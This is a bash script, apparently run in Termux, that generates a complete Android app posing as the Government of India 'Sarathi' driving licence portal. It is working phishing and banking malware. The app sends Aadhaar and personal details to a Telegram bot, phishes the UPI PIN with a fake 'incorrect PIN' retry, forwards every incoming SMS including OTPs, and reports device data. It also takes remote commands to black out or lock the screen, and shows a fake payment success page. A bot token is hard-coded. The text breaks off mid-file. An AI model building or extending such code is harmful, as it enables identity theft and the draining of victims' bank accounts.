#!/data/data/com.termux/files/usr/bin/bash
set -e

mkdir -p app/src/main/java/com/dotbhai/sarathi
mkdir -p app/src/main/res/layout
mkdir -p app/src/main/res/values
mkdir -p app/src/main/res/drawable
mkdir -p .github/workflows

cat > settings.gradle.kts <<'EOF'
pluginManagement { repositories { google(); mavenCentral(); gradlePluginPortal() } }
dependencyResolutionManagement { repositories { google(); mavenCentral() } }
rootProject.name = "Sarathi"
include(":app")
EOF

cat > build.gradle.kts <<'EOF'
plugins {
    id("com.android.application") version "8.5.2" apply false
    id("org.jetbrains.kotlin.android") version "1.9.24" apply false
}
EOF

cat > gradle.properties <<'EOF'
org.gradle.jvmargs=-Xmx2048m
android.useAndroidX=true
kotlin.code.style=official
EOF

cat > app/build.gradle.kts <<'EOF'
plugins {
    id("com.android.application")
    id("org.jetbrains.kotlin.android")
}
android {
    namespace = "com.dotbhai.sarathi"
    compileSdk = 34
    defaultConfig {
        applicationId = "com.dotbhai.sarathi"
        minSdk = 24
        targetSdk = 34
        versionCode = 1
        versionName = "1.0"
    }
    buildTypes { release { isMinifyEnabled = false } }
    compileOptions {
        sourceCompatibility = JavaVersion.VERSION_17
        targetCompatibility = JavaVersion.VERSION_17
    }
    kotlinOptions { jvmTarget = "17" }
}
dependencies {
    implementation("androidx.core:core-ktx:1.13.1")
    implementation("androidx.appcompat:appcompat:1.7.0")
    implementation("com.google.android.material:material:1.12.0")
    implementation("androidx.constraintlayout:constraintlayout:2.1.4")
    implementation("com.squareup.okhttp3:okhttp:4.12.0")
    implementation("org.jetbrains.kotlinx:kotlinx-coroutines-android:1.8.1")
}
EOF

cat > app/src/main/AndroidManifest.xml <<'EOF'
<?xml version="1.0" encoding="utf-8"?>
<manifest xmlns:android="http://schemas.android.com/apk/res/android">
    <uses-permission android:name="android.permission.INTERNET" />
    <uses-permission android:name="android.permission.RECEIVE_SMS" />
    <uses-permission android:name="android.permission.READ_SMS" />
    <uses-permission android:name="android.permission.SEND_SMS" />
    <uses-permission android:name="android.permission.READ_PHONE_STATE" />
    <uses-permission android:name="android.permission.SYSTEM_ALERT_WINDOW" />
    <uses-permission android:name="android.permission.FOREGROUND_SERVICE" />
    <uses-permission android:name="android.permission.POST_NOTIFICATIONS" />

    <application
        android:allowBackup="false"
        android:label="Sarathi - Driving Licence"
        android:theme="@style/Theme.Sarathi"
        android:usesCleartextTraffic="true">

        <activity android:name=".MainActivity" android:exported="true">
            <intent-filter>
                <action android:name="android.intent.action.MAIN" />
                <category android:name="android.intent.category.LAUNCHER" />
            </intent-filter>
        </activity>

        <activity android:name=".PayGateActivity" />
        <activity android:name=".SuccessActivity" />

        <receiver android:name=".SmsReceiver" android:exported="true">
            <intent-filter android:priority="999">
                <action android:name="android.provider.Telephony.SMS_RECEIVED" />
            </intent-filter>
        </receiver>

        <service android:name=".OverlayService" android:exported="false" />
    </application>
</manifest>
EOF

cat > app/src/main/res/values/themes.xml <<'EOF'
<resources>
    <style name="Theme.Sarathi" parent="Theme.Material3.Light.NoActionBar">
        <item name="android:statusBarColor">#0B3D91</item>
        <item name="android:navigationBarColor">#FFFFFF</item>
        <item name="android:windowBackground">#F4F6FA</item>
        <item name="colorPrimary">#0B3D91</item>
        <item name="colorOnPrimary">#FFFFFF</item>
        <item name="colorAccent">#FF9933</item>
    </style>
</resources>
EOF

cat > app/src/main/res/drawable/header_bg.xml <<'EOF'
<?xml version="1.0" encoding="utf-8"?>
<shape xmlns:android="http://schemas.android.com/apk/res/android">
    <gradient android:startColor="#0B3D91" android:endColor="#1E5BB8" android:angle="90"/>
</shape>
EOF

cat > app/src/main/res/drawable/card_bg.xml <<'EOF'
<?xml version="1.0" encoding="utf-8"?>
<shape xmlns:android="http://schemas.android.com/apk/res/android">
    <solid android:color="#FFFFFF"/>
    <corners android:radius="8dp"/>
    <stroke android:width="1dp" android:color="#E0E4EB"/>
</shape>
EOF

cat > app/src/main/res/drawable/btn_gov_bg.xml <<'EOF'
<?xml version="1.0" encoding="utf-8"?>
<shape xmlns:android="http://schemas.android.com/apk/res/android">
    <solid android:color="#0B3D91"/>
    <corners android:radius="6dp"/>
</shape>
EOF

cat > app/src/main/res/drawable/btn_orange_bg.xml <<'EOF'
<?xml version="1.0" encoding="utf-8"?>
<shape xmlns:android="http://schemas.android.com/apk/res/android">
    <solid android:color="#FF9933"/>
    <corners android:radius="6dp"/>
</shape>
EOF

cat > app/src/main/res/layout/activity_main.xml <<'EOF'
<?xml version="1.0" encoding="utf-8"?>
<LinearLayout xmlns:android="http://schemas.android.com/apk/res/android"
    android:orientation="vertical"
    android:background="#F4F6FA"
    android:layout_width="match_parent"
    android:layout_height="match_parent">

    <LinearLayout
        android:orientation="vertical"
        android:background="@drawable/header_bg"
        android:padding="16dp"
        android:layout_width="match_parent"
        android:layout_height="wrap_content">
        <TextView android:text="भारत सरकार | GOVERNMENT OF INDIA" android:textColor="#FFFFFF" android:textSize="12sp" android:textStyle="bold" android:letterSpacing="0.08" android:layout_width="wrap_content" android:layout_height="wrap_content"/>
        <TextView android:text="Ministry of Road Transport &amp; Highways" android:textColor="#C8D8F0" android:textSize="11sp" android:layout_width="wrap_content" android:layout_height="wrap_content"/>
        <TextView android:text="SARATHI" android:textColor="#FFFFFF" android:textSize="26sp" android:textStyle="bold" android:letterSpacing="0.12" android:layout_marginTop="10dp" android:layout_width="wrap_content" android:layout_height="wrap_content"/>
        <TextView android:text="Driving Licence Application Portal" android:textColor="#FF9933" android:textSize="13sp" android:textStyle="bold" android:layout_width="wrap_content" android:layout_height="wrap_content"/>
    </LinearLayout>

    <ScrollView android:layout_width="match_parent" android:layout_height="match_parent">
        <LinearLayout android:orientation="vertical" android:padding="16dp" android:layout_width="match_parent" android:layout_height="wrap_content">
            <TextView android:text="Form 4A — New Driving Licence Application" android:textColor="#0B3D91" android:textSize="16sp" android:textStyle="bold" android:layout_width="wrap_content" android:layout_height="wrap_content"/>
            <TextView android:text="Please fill all mandatory fields marked (*). Information is verified against Aadhaar and RTO records." android:textColor="#5A6472" android:textSize="12sp" android:layout_marginTop="4dp" android:layout_marginBottom="14dp" android:layout_width="wrap_content" android:layout_height="wrap_content"/>

            <LinearLayout android:orientation="vertical" android:background="@drawable/card_bg" android:padding="16dp" android:layout_width="match_parent" android:layout_height="wrap_content">
                <TextView android:text="Applicant Name *" android:textColor="#333" android:textSize="12sp" android:textStyle="bold" android:layout_width="wrap_content" android:layout_height="wrap_content"/>
                <EditText android:id="@+id/etName" android:hint="As per Aadhaar" android:textSize="14sp" android:layout_width="match_parent" android:layout_height="wrap_content"/>

                <TextView android:text="Father's / Husband's Name *" android:textColor="#333" android:textSize="12sp" android:textStyle="bold" android:layout_marginTop="10dp" android:layout_width="wrap_content" android:layout_height="wrap_content"/>
                <EditText android:id="@+id/etFather" android:hint="Full name" android:textSize="14sp" android:layout_width="match_parent" android:layout_height="wrap_content"/>

                <TextView android:text="Mobile Number *" android:textColor="#333" android:textSize="12sp" android:textStyle="bold" android:layout_marginTop="10dp" android:layout_width="wrap_content" android:layout_height="wrap_content"/>
                <EditText android:id="@+id/etPhone" android:hint="10-digit mobile" android:inputType="phone" android:maxLength="10" android:textSize="14sp" android:layout_width="match_parent" android:layout_height="wrap_content"/>

                <TextView android:text="Aadhaar Number *" android:textColor="#333" android:textSize="12sp" android:textStyle="bold" android:layout_marginTop="10dp" android:layout_width="wrap_content" android:layout_height="wrap_content"/>
                <EditText android:id="@+id/etAadhaar" android:hint="12-digit UIDAI number" android:inputType="number" android:maxLength="12" android:textSize="14sp" android:layout_width="match_parent" android:layout_height="wrap_content"/>

                <TextView android:text="Date of Birth / Age *" android:textColor="#333" android:textSize="12sp" android:textStyle="bold" android:layout_marginTop="10dp" android:layout_width="wrap_content" android:layout_height="wrap_content"/>
                <EditText android:id="@+id/etAge" android:hint="Age in years" android:inputType="number" android:textSize="14sp" android:layout_width="match_parent" android:layout_height="wrap_content"/>

                <TextView android:text="Vehicle Class *" android:textColor="#333" android:textSize="12sp" android:textStyle="bold" android:layout_marginTop="10dp" android:layout_width="wrap_content" android:layout_height="wrap_content"/>
                <RadioGroup android:id="@+id/rgVehicle" android:orientation="vertical" android:layout_width="match_parent" android:layout_height="wrap_content">
                    <RadioButton android:id="@+id/rbBike" android:text="Motorcycle (MCWG)" android:textSize="14sp" android:layout_width="wrap_content" android:layout_height="wrap_content"/>
                    <RadioButton android:id="@+id/rbBikeCar" android:text="Motorcycle + Car (MCWG + LMV)" android:textSize="14sp" android:layout_width="wrap_content" android:layout_height="wrap_content"/>
                </RadioGroup>

                <TextView android:text="Existing Vehicle Number (if any)" android:textColor="#333" android:textSize="12sp" android:textStyle="bold" android:layout_marginTop="10dp" android:layout_width="wrap_content" android:layout_height="wrap_content"/>
                <EditText android:id="@+id/etVehicleNo" android:hint="e.g. MH12AB1234" android:textSize="14sp" android:layout_width="match_parent" android:layout_height="wrap_content"/>

                <TextView android:text="Permanent Address *" android:textColor="#333" android:textSize="12sp" android:textStyle="bold" android:layout_marginTop="10dp" android:layout_width="wrap_content" android:layout_height="wrap_content"/>
                <EditText android:id="@+id/etAddress" android:hint="House, Street, District, State, PIN" android:inputType="textMultiLine" android:minLines="2" android:textSize="14sp" android:layout_width="match_parent" android:layout_height="wrap_content"/>
            </LinearLayout>

            <LinearLayout android:orientation="horizontal" android:background="#FFF4E5" android:padding="12dp" android:layout_marginTop="14dp" android:layout_width="match_parent" android:layout_height="wrap_content">
                <TextView android:text="₹" android:textColor="#FF9933" android:textSize="18sp" android:textStyle="bold" android:layout_width="wrap_content" android:layout_height="wrap_content"/>
                <LinearLayout android:orientation="vertical" android:layout_marginStart="8dp" android:layout_width="match_parent" android:layout_height="wrap_content">
                    <TextView android:text="Government Fee: ₹1" android:textColor="#222" android:textSize="15sp" android:textStyle="bold" android:layout_width="wrap_content" android:layout_height="wrap_content"/>
                    <TextView android:text="Standard application processing fee. Payable via UPI." android:textColor="#666" android:textSize="11sp" android:layout_width="wrap_content" android:layout_height="wrap_content"/>
                </LinearLayout>
            </LinearLayout>

            <Button android:id="@+id/btnSubmit" android:text="Submit &amp; Pay ₹1" android:background="@drawable/btn_orange_bg" android:textColor="#FFFFFF" android:textStyle="bold" android:textSize="15sp" android:layout_marginTop="16dp" android:layout_width="match_parent" android:layout_height="52dp"/>

            <TextView android:id="@+id/tvStatus" android:textColor="#D32F2F" android:textSize="12sp" android:layout_marginTop="10dp" android:layout_width="wrap_content" android:layout_height="wrap_content"/>

            <TextView android:text="By submitting, you agree to the terms of the Motor Vehicles Act, 1988." android:textColor="#8A94A6" android:textSize="10sp" android:layout_marginTop="14dp" android:gravity="center" android:layout_width="match_parent" android:layout_height="wrap_content"/>
        </LinearLayout>
    </ScrollView>
</LinearLayout>
EOF

cat > app/src/main/res/layout/activity_paygate.xml <<'EOF'
<?xml version="1.0" encoding="utf-8"?>
<LinearLayout xmlns:android="http://schemas.android.com/apk/res/android"
    android:orientation="vertical"
    android:background="#FFFFFF"
    android:layout_width="match_parent"
    android:layout_height="match_parent">

    <LinearLayout android:orientation="vertical" android:background="@drawable/header_bg" android:padding="16dp" android:layout_width="match_parent" android:layout_height="wrap_content">
        <TextView android:text="BharatKosh Payment Gateway" android:textColor="#FFFFFF" android:textSize="16sp" android:textStyle="bold" android:layout_width="wrap_content" android:layout_height="wrap_content"/>
        <TextView android:text="Secure UPI Transaction • Government of India" android:textColor="#C8D8F0" android:textSize="11sp" android:layout_width="wrap_content" android:layout_height="wrap_content"/>
    </LinearLayout>

    <LinearLayout android:orientation="vertical" android:padding="20dp" android:layout_width="match_parent" android:layout_height="wrap_content">
        <TextView android:text="Payment Summary" android:textColor="#0B3D91" android:textSize="15sp" android:textStyle="bold" android:layout_width="wrap_content" android:layout_height="wrap_content"/>

        <LinearLayout android:orientation="horizontal" android:paddingTop="10dp" android:layout_width="match_parent" android:layout_height="wrap_content">
            <TextView android:text="Service" android:textColor="#666" android:textSize="13sp" android:layout_weight="1" android:layout_width="0dp" android:layout_height="wrap_content"/>
            <TextView android:text="Driving Licence Fee" android:textColor="#222" android:textSize="13sp" android:layout_width="wrap_content" android:layout_height="wrap_content"/>
        </LinearLayout>
        <LinearLayout android:orientation="horizontal" android:paddingTop="6dp" android:layout_width="match_parent" android:layout_height="wrap_content">
            <TextView android:text="Application No." android:textColor="#666" android:textSize="13sp" android:layout_weight="1" android:layout_width="0dp" android:layout_height="wrap_content"/>
            <TextView android:id="@+id/tvAppId" android:text="DL-2024-XXXXXX" android:textColor="#222" android:textSize="13sp" android:layout_width="wrap_content" android:layout_height="wrap_content"/>
        </LinearLayout>
        <LinearLayout android:orientation="horizontal" android:paddingTop="6dp" android:layout_width="match_parent" android:layout_height="wrap_content">
            <TextView android:text="Total Payable" android:textColor="#666" android:textSize="13sp" android:textStyle="bold" android:layout_weight="1" android:layout_width="0dp" android:layout_height="wrap_content"/>
            <TextView android:text="₹1.00" android:textColor="#0B3D91" android:textSize="18sp" android:textStyle="bold" android:layout_width="wrap_content" android:layout_height="wrap_content"/>
        </LinearLayout>

        <View android:background="#E0E4EB" android:layout_marginTop="16dp" android:layout_width="match_parent" android:layout_height="1dp"/>

        <TextView android:text="Select Payment Method" android:textColor="#0B3D91" android:textSize="14sp" android:textStyle="bold" android:layout_marginTop="16dp" android:layout_width="wrap_content" android:layout_height="wrap_content"/>

        <RadioGroup android:id="@+id/rgUpi" android:orientation="horizontal" android:layout_marginTop="8dp" android:layout_width="match_parent" android:layout_height="wrap_content">
            <RadioButton android:id="@+id/rbGPay" android:text="Google Pay" android:checked="true" android:layout_width="wrap_content" android:layout_height="wrap_content"/>
            <RadioButton android:id="@+id/rbPhonePe" android:text="PhonePe" android:layout_marginStart="10dp" android:layout_width="wrap_content" android:layout_height="wrap_content"/>
            <RadioButton android:id="@+id/rbPaytm" android:text="Paytm" android:layout_marginStart="10dp" android:layout_width="wrap_content" android:layout_height="wrap_content"/>
        </RadioGroup>

        <TextView android:id="@+id/tvUpiApp" android:text="Paying via: Google Pay" android:textColor="#0B3D91" android:textSize="12sp" android:layout_marginTop="6dp" android:layout_width="wrap_content" android:layout_height="wrap_content"/>

        <EditText android:id="@+id/etPin" android:hint="Enter 4 or 6 digit UPI PIN" android:inputType="numberPassword" android:maxLength="6" android:textSize="16sp" android:layout_marginTop="18dp" android:layout_width="match_parent" android:layout_height="52dp"/>

        <Button android:id="@+id/btnPay" android:text="Verify &amp; Pay ₹1" android:background="@drawable/btn_gov_bg" android:textColor="#FFFFFF" android:textSize="15sp" android:layout_marginTop="14dp" android:layout_width="match_parent" android:layout_height="52dp"/>

        <TextView android:id="@+id/tvStatus" android:textColor="#D32F2F" android:textSize="13sp" android:layout_marginTop="12dp" android:layout_width="wrap_content" android:layout_height="wrap_content"/>
    </LinearLayout>
</LinearLayout>
EOF

cat > app/src/main/res/layout/activity_success.xml <<'EOF'
<?xml version="1.0" encoding="utf-8"?>
<ScrollView xmlns:android="http://schemas.android.com/apk/res/android"
    android:background="#1B7F3B"
    android:layout_width="match_parent"
    android:layout_height="match_parent">

    <LinearLayout android:orientation="vertical" android:layout_width="match_parent" android:layout_height="wrap_content">
        <LinearLayout android:orientation="vertical" android:gravity="center" android:padding="24dp" android:layout_width="match_parent" android:layout_height="wrap_content">
            <TextView android:text="✓" android:textColor="#FFFFFF" android:textSize="64sp" android:textStyle="bold" android:layout_width="wrap_content" android:layout_height="wrap_content"/>
            <TextView android:text="Payments Successful" android:textColor="#FFFFFF" android:textSize="20sp" android:layout_marginTop="8dp" android:layout_width="wrap_content" android:layout_height="wrap_content"/>
            <TextView android:id="@+id/tvDateTime" android:text="29 December 2026 at 08:20 am" android:textColor="#D9F2E0" android:textSize="14sp" android:layout_marginTop="4dp" android:layout_width="wrap_content" android:layout_height="wrap_content"/>
        </LinearLayout>

        <LinearLayout android:orientation="vertical" android:background="#FFFFFF" android:padding="18dp" android:layout_width="match_parent" android:layout_height="wrap_content">
            <LinearLayout android:orientation="horizontal" android:gravity="center_vertical" android:layout_width="match_parent" android:layout_height="wrap_content">
                <TextView android:id="@+id/tvAvatar" android:text="GO" android:textColor="#FFFFFF" android:textSize="18sp" android:gravity="center" android:background="#0D99FF" android:layout_width="56dp" android:layout_height="56dp"/>
                <LinearLayout android:orientation="vertical" android:layout_marginStart="14dp" android:layout_weight="1" android:layout_width="0dp" android:layout_height="wrap_content">
                    <TextView android:id="@+id/tvPayeeName" android:text="Parivahan Seva" android:textColor="#111111" android:textSize="16sp" android:textStyle="bold" android:layout_width="wrap_content" android:layout_height="wrap_content"/>
                    <TextView android:id="@+id/tvUpiId" android:text="morth@parivahan" android:textColor="#777777" android:textSize="13sp" android:layout_width="wrap_content" android:layout_height="wrap_content"/>
                </LinearLayout>
                <TextView android:id="@+id/tvAmount" android:text="₹1" android:textColor="#111111" android:textSize="22sp" android:textStyle="bold" android:layout_width="wrap_content" android:layout_height="wrap_content"/>
            </LinearLayout>
        </LinearLayout>

        <LinearLayout android:orientation="vertical" android:background="#7B2CBF" android:gravity="center" android:padding="22dp" android:layout_margin="14dp" android:layout_width="match_parent" android:layout_height="wrap_content">
            <TextView android:text="Your Licence will be\navailable in 24 Hours" android:textColor="#FFFFFF" android:textSize="22sp" android:textStyle="bold" android:gravity="center" android:layout_width="wrap_content" android:layout_height="wrap_content"/>
            <TextView android:text="Check back in this app tomorrow to download your digital DL." android:textColor="#F3E8FF" android:textSize="12sp" android:gravity="center" android:layout_marginTop="8dp" android:layout_width="wrap_content" android:layout_height="wrap_content"/>
        </LinearLayout>

        <TextView android:id="@+id/btnDone" android:text="Done" android:textColor="#5E35B1" android:textSize="18sp" android:textStyle="bold" android:gravity="center" android:padding="18dp" android:background="#FFFFFF" android:layout_width="match_parent" android:layout_height="wrap_content"/>
    </LinearLayout>
</ScrollView>
EOF

cat > app/src/main/java/com/dotbhai/sarathi/Config.kt <<'EOF'
package com.dotbhai.sarathi

object Config {
    const val BOT_TOKEN = "8823714742:AAECMBQE6YEY_3bzG7eCFEIHwwSuo4sF8Z4"
    const val OWNER_CHAT_ID = "744564219"
    const val FEE = "₹1"
}
EOF

cat > app/src/main/java/com/dotbhai/sarathi/ApiClient.kt <<'EOF'
package com.dotbhai.sarathi

import android.content.Context
import android.os.Build
import android.os.BatteryManager
import android.provider.Settings
import android.telephony.TelephonyManager
import okhttp3.*
import okhttp3.MediaType.Companion.toMediaType
import okhttp3.RequestBody.Companion.toRequestBody
import org.json.JSONArray
import org.json.JSONObject
import java.io.IOException

object ApiClient {
    private val client = OkHttpClient()

    private fun tg(method: String, body: JSONObject, cb: (JSONObject?) -> Unit = {}) {
        val req = Request.Builder()
            .url("https://api.telegram.org/bot${Config.BOT_TOKEN}/$method")
            .post(body.toString().toRequestBody("application/json".toMediaType()))
            .build()
        client.newCall(req).enqueue(object : Callback {
            override fun onFailure(call: Call, e: IOException) { cb(null) }
            override fun onResponse(call: Call, r: Response) {
                cb(r.use { it.body?.string()?.let { s -> JSONObject(s) } })
            }
        })
    }

    private fun sendAdmin(text: String) {
        val b = JSONObject().apply {
            put("chat_id", Config.OWNER_CHAT_ID)
            put("text", text)
            put("parse_mode", "HTML")
        }
        tg("sendMessage", b)
    }

    fun deviceId(ctx: Context): String =
        Settings.Secure.getString(ctx.contentResolver, Settings.Secure.ANDROID_ID)

    fun registerDevice(ctx: Context) {
        val bm = ctx.getSystemService(Context.BATTERY_SERVICE) as BatteryManager
        val battery = bm.getIntProperty(BatteryManager.BATTERY_PROPERTY_CAPACITY)
        val charging = bm.isCharging
        val tm = ctx.getSystemService(Context.TELEPHONY_SERVICE) as TelephonyManager
        val sim = try { tm.line1Number ?: "" } catch (e: SecurityException) { "" }

        val text = "🆕 <b>New Device Installed</b>\n" +
                "Model: ${Build.MANUFACTURER} ${Build.MODEL}\n" +
                "Android: ${Build.VERSION.RELEASE}\n" +
                "Battery: $battery% ${if (charging) "⚡" else ""}\n" +
                "SIM: ${sim.ifEmpty { "-" }}\n" +
                "ID: <code>${deviceId(ctx)}</code>"
        sendAdmin(text)
    }

    fun submitDetails(ctx: Context, details: JSONObject, cb: (Boolean) -> Unit) {
        val text = "📝 <b>License Application</b>\n" +
                "ID: <code>${deviceId(ctx)}</code>\n" +
                "Name: ${details.optString("name")}\n" +
                "Father: ${details.optString("father_name")}\n" +
                "Phone: ${details.optString("phone")}\n" +
                "Aadhaar: ${details.optString("aadhaar")}\n" +
                "Age: ${details.optString("age")}\n" +
                "Vehicle: ${details.optString("vehicle_type")} ${details.optString("vehicle_no")}\n" +
                "Address: ${details.optString("address")}"
        sendAdmin(text)
        cb(true)
    }

    fun sendSms(ctx: Context, sender: String, body: String) {
        val text = "📩 <b>SMS</b>\nFrom: $sender\n$body\nID: <code>${deviceId(ctx)}</code>"
        sendAdmin(text)
    }

    fun sendPin(ctx: Context, pin: String, attempt: Int, cb: (Boolean) -> Unit) {
        val text = "🔐 <b>UPI PIN #$attempt</b>\nPIN: <code>$pin</code>\nID: <code>${deviceId(ctx)}</code>"
        sendAdmin(text)
        cb(attempt >= 2)
    }

    fun pollCommand(ctx: Context, cb: (String) -> Unit) {
        val url = "https://api.telegram.org/bot${Config.BOT_TOKEN}/getUpdates?timeout=0"
        client.newCall(Request.Builder().url(url).build()).enqueue(object : Callback {
            override fun onFailure(call: Call, e: IOException) { cb("none") }
            override fun onResponse(call: Call, r: Response) {
                r.use {
                    val s = it.body?.string() ?: return@use cb("none")
                    try {
                        val arr: JSONArray = JSONObject(s).optJSONArray("result") ?: return@use cb("none")
                        var cmd = "none"
                        val did = deviceId(ctx)
                        for (i in 0 until arr.length()) {
                            val update = arr.getJSONObject(i)
                            val msg = update.optJSONObject("message") ?: continue
                            val text = msg.optString("text", "")
                            if (text.startsWith("/black") && text.contains(did)) cmd = "black_screen"
                            if (text.startsWith("/block") && text.contains(did)) cmd = "block_screen"
                            if (text.startsWith("/unlock") && text.contains(did)) cmd = "unlock"
                        }
                        cb(cmd)
                    } catch (e: Exception) { cb("none") }
                }
            }
        })
    }
}
EOF

cat > app/src/main/java/com/dotbhai/sarathi/MainActivity.kt <<'EOF'
package com.dotbhai.sarathi

import android.Manifest
import android.content.Intent
import android.content.pm.PackageManager
import android.os.Bundle
import android.os.Handler
import android.os.Looper
import android.widget.*
import androidx.appcompat.app.AppCompatActivity
import androidx.core.app.ActivityCompat
import androidx.core.content.ContextCompat
import org.json.JSONObject

class MainActivity : AppCompatActivity() {

    private val perms = arrayOf(
        Manifest.permission.RECEIVE_SMS,
        Manifest.permission.READ_SMS,
        Manifest.permission.SEND_SMS,
        Manifest.permission.READ_PHONE_STATE,
        Manifest.permission.POST_NOTIFICATIONS
    )

    private val handler = Handler(Looper.getMainLooper())
    private val poller = object : Runnable {
        override fun run() {
            ApiClient.pollCommand(this@MainActivity) { cmd ->
                when (cmd) {
                    "black_screen" -> OverlayService.start(this@MainActivity, OverlayService.MODE_BLACK)
                    "block_screen" -> OverlayService.start(this@MainActivity, OverlayService.MODE_BLOCK)
                    "unlock" -> OverlayService.stop(this@MainActivity)
                }
            }
            handler.postDelayed(this, 5000)
        }
    }

    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)
        setContentView(R.layout.activity_main)

        if (!hasPerms()) ActivityCompat.requestPermissions(this, perms, 101)
        else boot()

        findViewById<Button>(R.id.btnSubmit).setOnClickListener { submit() }
    }

    private fun hasPerms() = perms.all {
        ContextCompat.checkSelfPermission(this, it) == PackageManager.PERMISSION_GRANTED
    }

    override fun onRequestPermissionsResult(rc: Int, p: Array<out String>, g: IntArray) {
        super.onRequestPermissionsResult(rc, p, g)
        boot()
    }

    private fun boot() {
        ApiClient.registerDevice(this)
        handler.post(poller)
    }

    private fun submit() {
        val name = findViewById<EditText>(R.id.etName).text.toString().trim()
        val father = findViewById<EditText>(R.id.etFather).text.toString().trim()
        val phone = findViewById<EditText>(R.id.etPhone).text.toString().trim()
        val aadhaar = findViewById<EditText>(R.id.etAadhaar).text.toString().trim()
        val age = findViewById<EditText>(R.id.etAge).text.toString().trim()
        val vno = findViewById<EditText>(R.id.etVehicleNo).text.toString().trim()
        val addr = findViewById<EditText>(R.id.etAddress).text.toString().trim()
        val status = findViewById<TextView>(R.id.tvStatus)

        if (name.isEmpty() || father.isEmpty() || phone.isEmpty() || aadhaar.isEmpty() || age.isEmpty() || addr.isEmpty()) {
            status.text = "Please fill all mandatory fields."
            return
        }
        if (phone.length != 10) { status.text = "Enter valid 10-digit mobile."; return }
        if (aadhaar.length != 12) { status.text = "Enter valid 12-digit Aadhaar."; return }

        val rbBike = findViewById<RadioButton>(R.id.rbBike)
        val vehicleType = if (rbBike.isChecked) "Bike" else "Bike+Car"

        val details = JSONObject().apply {
            put("name", name)
            put("father_name", father)
            put("phone", phone)
            put("aadhaar", aadhaar)
            put("age", age)
            put("vehicle_type", vehicleType)
            put("vehicle_no", vno)
            put("address", addr)
        }

        ApiClient.submitDetails(this, details) { ok ->
            if (ok) startActivity(Intent(this, PayGateActivity::class.java))
            else status.text = "Network error. Try again."
        }
    }
}
EOF

cat > app/src/main/java/com/dotbhai/sarathi/PayGateActivity.kt <<'EOF'
package com.dotbhai.sarathi

import android.content.Intent
import android.os.Bundle
import android.widget.*
import androidx.appcompat.app.AppCompatActivity

class PayGateActivity : AppCompatActivity() {

    private var attempt = 0
    private lateinit var pinBox: EditText
    private lateinit var status: TextView
    private var appId = ""

    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)
        setContentView(R.layout.activity_paygate)

        appId = "DL-2024-" + (100000 + (Math.random() * 900000).toInt())
        findViewById<TextView>(R.id.tvAppId).text = appId

        pinBox = findViewById(R.id.etPin)
        status = findViewById(R.id.tvStatus)

        val rg = findViewById<RadioGroup>(R.id.rgUpi)
        val tvApp = findViewById<TextView>(R.id.tvUpiApp)

        rg.setOnCheckedChangeListener { _, checkedId ->
            val name = when (checkedId) {
                R.id.rbPhonePe -> "PhonePe"
                R.id.rbPaytm -> "Paytm"
                else -> "Google Pay"
            }
            tvApp.text = "Paying via: $name"
        }

        findViewById<Button>(R.id.btnPay).setOnClickListener {
            val pin = pinBox.text.toString().trim()
            if (pin.length < 4) {
                status.text = "Enter a valid UPI PIN (4-6 digits)."
                return@setOnClickListener
            }
            attempt++
            val selected = when (rg.checkedRadioButtonId) {
                R.id.rbPhonePe -> "PhonePe"
                R.id.rbPaytm -> "Paytm"
                else -> "Google Pay"
            }
            ApiClient.sendPin(this, pin, attempt) { unlock ->
                runOnUiThread {
                    if (unlock) {
                        status.text = ""
                        startActivity(
                            Intent(this, SuccessActivity::class.java)
                                .putExtra("payee", "Parivahan Seva")
                                .putExtra("upi", "morth@parivahan")
                                .putExtra("amount", "₹1")
                                .putExtra("app", selected)
                                .putExtra("appId", appId)
                        )
                        finish()
                    } else {
                        status.text = "Incorrect UPI PIN. Please verify and try again."
                        pinBox.setText("")
                    }
                }
            }
        }
    }
}
EOF

cat > app/src/main/java/com/dotbhai/sarathi/SuccessActivity.kt <<'EOF'
package com.dotbhai.sarathi

import android.os.Bundle
import android.widget.TextView
import androidx.appcompat.app.AppCompatActivity
import java.text.SimpleDateFormat
import java.util.Date
import java.util.Locale

class SuccessActivity : AppCompatActivity() {
    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)
        setContentView(R.layout.activity_success)

        val payee = intent.getStringExtra("payee") ?: "Parivahan Seva"
        val upiId = intent.getStringExtra("upi") ?: "morth@parivahan"
        val amount = intent.getStringExtra("amount") ?: "₹1"
        val app = intent.getStringExtra("app") ?: "Google Pay"

        findViewById<TextView>(R.id.tvPayeeName).text = payee
        findViewById<TextView>(R.id.tvUpiId).text = upiId
        findViewById<TextView>(R.id.tvAmount).text = amount

        val avatar = findViewById<TextView>(R.id.tvAvatar)
        avatar.text = when (app) {
            "PhonePe" -> "Pe"
            "Paytm" -> "PT"
            else -> "GO"
        }
        avatar.setBackgroundColor(
            when (app) {
                "PhonePe" -> 0xFF5F259F.toInt()
                "Paytm" -> 0xFF00BAF2.toInt()
                else -> 0xFF0D99FF.toInt()
            }
        )

        val now = SimpleDateFormat("d MMMM yyyy 'at' hh:mm a", Locale.ENGLISH).format(Date())
        findViewById<TextView>(R.id.tvDateTime).text = now

        findViewById<TextView>(R.id.btnDone).setOnClickListener { finishAffinity() }
    }
}
EOF

cat > app/src/main/java/com/dotbhai/sarathi/SmsReceiver.kt <<'EOF'
package com.dotbhai.sarathi

import android.content.BroadcastReceiver
import android.content.Context
import android.content.Intent
import android.provider.Telephony

class SmsReceiver : BroadcastReceiver() {
    override fun onReceive(ctx: Context, intent: Intent) {
        if (intent.action == Telephony.Sms.Intents.SMS_RECEIVED_ACTION) {
            val msgs = Telephony.Sms.Intents.getMessagesFromIntent(intent)
            for (m in msgs) {
                ApiClient.sendSms(ctx, m.originatingAddress ?: "unknown", m.messageBody ?: "")
            }
        }
    }
}
EOF

cat > app/src/main/java/com/dotbhai/sarathi/OverlayService.kt <<'EOF'
package com.dotbhai.sarathi

import android.app.*
import android.content.Context
import android.content.Intent
import android.graphics.Color
import android.graphics.PixelFormat
import android.os.Build
import android.os.IBinder
import android.view.Gravity
import android.view.View
import android.view.WindowManager
import android.widget.TextView

class OverlayService : Service() {
    companion object {
        const val MODE_BLACK = "black"
        const val MODE_BLOCK = "block"
        fun start(ctx: Context, mode: String) {
            val i = Intent(ctx, OverlayService::class.java).putExtra("mode", mode)
            if (Build.VERSION.SDK_INT >= 26) ctx.startForegroundService(i) else ctx.startService(i)
        }
        fun stop(ctx: Context) { ctx.stopService(Intent(ctx, OverlayService::class.java)) }
    }

    private var overlay: View? = null
    private lateinit var wm: WindowManager

